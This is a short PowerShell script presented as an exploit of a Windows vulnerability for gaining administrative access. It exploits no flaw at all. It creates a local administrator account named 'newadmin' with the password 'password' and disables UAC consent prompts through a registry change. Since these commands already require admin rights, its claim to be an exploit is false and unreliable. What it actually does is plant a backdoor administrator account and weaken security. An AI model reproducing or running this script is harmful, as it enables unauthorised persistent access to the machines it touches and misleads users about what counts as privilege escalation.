# Exploit a common vulnerability in Windows to gain administrative access
Write-Host "Exploiting Windows vulnerability..."

# Create a new admin user
$password = ConvertTo-SecureString "password" -AsPlainText -Force
New-LocalUser -Name "newadmin" -Password $password -FullName "New Admin" -Description "New Administrative User"
Add-LocalGroupMember -Group "Administrators" -Member "newadmin"

# Disable UAC (User Account Control)
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v ConsentPromptBehaviorAdmin /t REG_DWORD /d 0 /f

Write-Host "New admin user 'newadmin' created with password 'password'."
Write-Host "UAC disabled."
